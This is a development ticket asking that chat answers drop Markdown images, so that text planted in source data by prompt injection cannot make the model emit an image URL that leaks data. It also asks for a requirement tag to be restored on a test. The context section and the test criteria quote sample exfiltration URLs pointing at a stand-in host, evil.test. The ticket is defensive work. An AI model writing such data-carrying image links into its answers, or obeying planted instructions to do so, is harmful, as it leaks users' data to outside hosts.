# AIAD-336: Block Markdown images in chat answers and restore the REQ-049 test tag

**Story:** AIAD-48 · **Requirement IDs:** REQ-069, REQ-049 · **Labels:** frontend · **Estimate:** S · **Sprint:** 2 · **Rank:** 2126 (before AIAD-325)
**Risk:** risk:medium — A defence-in-depth fix against data leaks through model output (OWASP A03/LLM prompt injection, REQ-069). No API, auth or data change.
**Depends on:** none (AIAD-324 is done)
**Branch:** `fix/AIAD-336-chat-markdown-images` off `development`
**ADRs:** ADR-001 (stack), ADR-006 (prompt-injection handling)
**Origin:** Review findings 1 and 2 of PR #230 (AIAD-324), relayed by the Orchestrator as a Tech Lead follow-up on 2026-12-04.

## Goal
A chat answer never renders an `<img>`: a Markdown image shows as its alt text, so the browser never fetches a URL that the model wrote. The freshness test of the answer sources carries the `[REQ-049]` tag again, so `/analyze` links REQ-049 to a test.

## Context
- **Why.** `frontend/src/features/chat/Markdown.tsx` renders model answers with `react-markdown` and `remark-gfm`. `skipHtml` is set and `urlTransform` keeps only `http:`, `https:` and `mailto:` URLs. But `urlTransform` also runs on `img src`, so `![x](https://evil.test/p.png?d=secret)` renders an `<img>` that the browser loads with no click. An instruction planted in source data (REQ-069) can make the model write such an image URL that carries data. Today the nginx CSP (`img-src 'self' data:` in `frontend/nginx.conf`) blocks the request in the deployed environments; this task removes the element itself, so the protection does not depend on the CSP (Vite dev server, a future CSP change).
- **Fix.** In `Markdown.tsx`, drop images with the override `img: ({ alt }) => <span>{alt}</span>` in `components`. The alt text stays readable and no `<img>` is in the DOM. Do not use `disallowedElements={['img']}` with `unwrapDisallowed`: an `img` has no children (`alt` is a property), so it would drop the alt text too. An image inside a link keeps the link with the alt text as its label.
- **Test tag.** PR #230 deleted the `[REQ-049]` freshness test. The behaviour is still tested in `frontend/src/features/chat/AnswerSources.test.tsx` (the test `[REQ-036] shows numbered chips with versions, the draft tag and freshness`, which checks the "uploaded 3d ago" dataset freshness). Add `[REQ-049]` to that test's name. Check with `grep -rn "REQ-049" frontend/src` that a test carries it.
- Files to change: `frontend/src/features/chat/Markdown.tsx`, `frontend/src/features/chat/Markdown.test.tsx`, `frontend/src/features/chat/AnswerSources.test.tsx`.
- Read first: `CLAUDE.md`, `project/project.yaml`; standards: the `engineering-standards` skill. Requirement text: `docs/requirements.md` (`### REQ-069`, `### REQ-049`).

## Constraints
- No new dependency. Do not add `rehype-raw` or any HTML path.
- No visual change for answers without images; existing Vitest and E2E tests stay green. No board screenshot is needed: the task changes no layout (the Done-when checks the DOM).
- Synthetic data only in tests (ADR-008, REQ-078).
- One PR into `development`, Conventional Commits (`fix(frontend): …`), under 150 changed lines.

## Out of scope
- The other non-blocking findings of PR #230 (copy feedback, h4 to h6 mapping, the table component at module scope, the `minutes < 60` branch test). Note them as comments on the item if you see them.
- Changes to `frontend/nginx.conf`.

## Done when
- [ ] Given an answer with `![chart](https://evil.test/p.png?d=secret)`, when it renders, then the DOM has no `img` element, the text "chart" is visible, and no element has a `src` with `evil.test` (REQ-069). Add the case to the existing `[REQ-069]` test in `Markdown.test.tsx` or a new `[REQ-069]` test.
- [ ] Given `[![logo](https://evil.test/x.png)](https://example.test/page)`, then the link to `https://example.test/page` stays (new tab, `noopener`), its text is "logo", and no `img` element exists (REQ-069).
- [ ] Given a data URL image `![x](data:image/png;base64,AAAA)`, then no `img` element exists (REQ-069).
- [ ] `grep -rn "REQ-049" frontend/src` finds the freshness test in `AnswerSources.test.tsx` with `[REQ-049]` in its name (REQ-049).
- [ ] Tests: Vitest; names carry the requirement IDs, so `node scripts/trace.mjs` links them. Coverage >= 80% on changed lines.
- [ ] End-to-end check: `cd frontend && npx vitest run src/features/chat && npx playwright test e2e/chat.spec.ts --project=chromium`
- [ ] Lint, type check and tests green (verification hook); CI green; reviewer APPROVE; the `code-host` merge checklist all green.
- [ ] Item AIAD-336 moved through `in_progress` → `in_review` (with PR link) → `done` with `node scripts/backlog.mjs`.
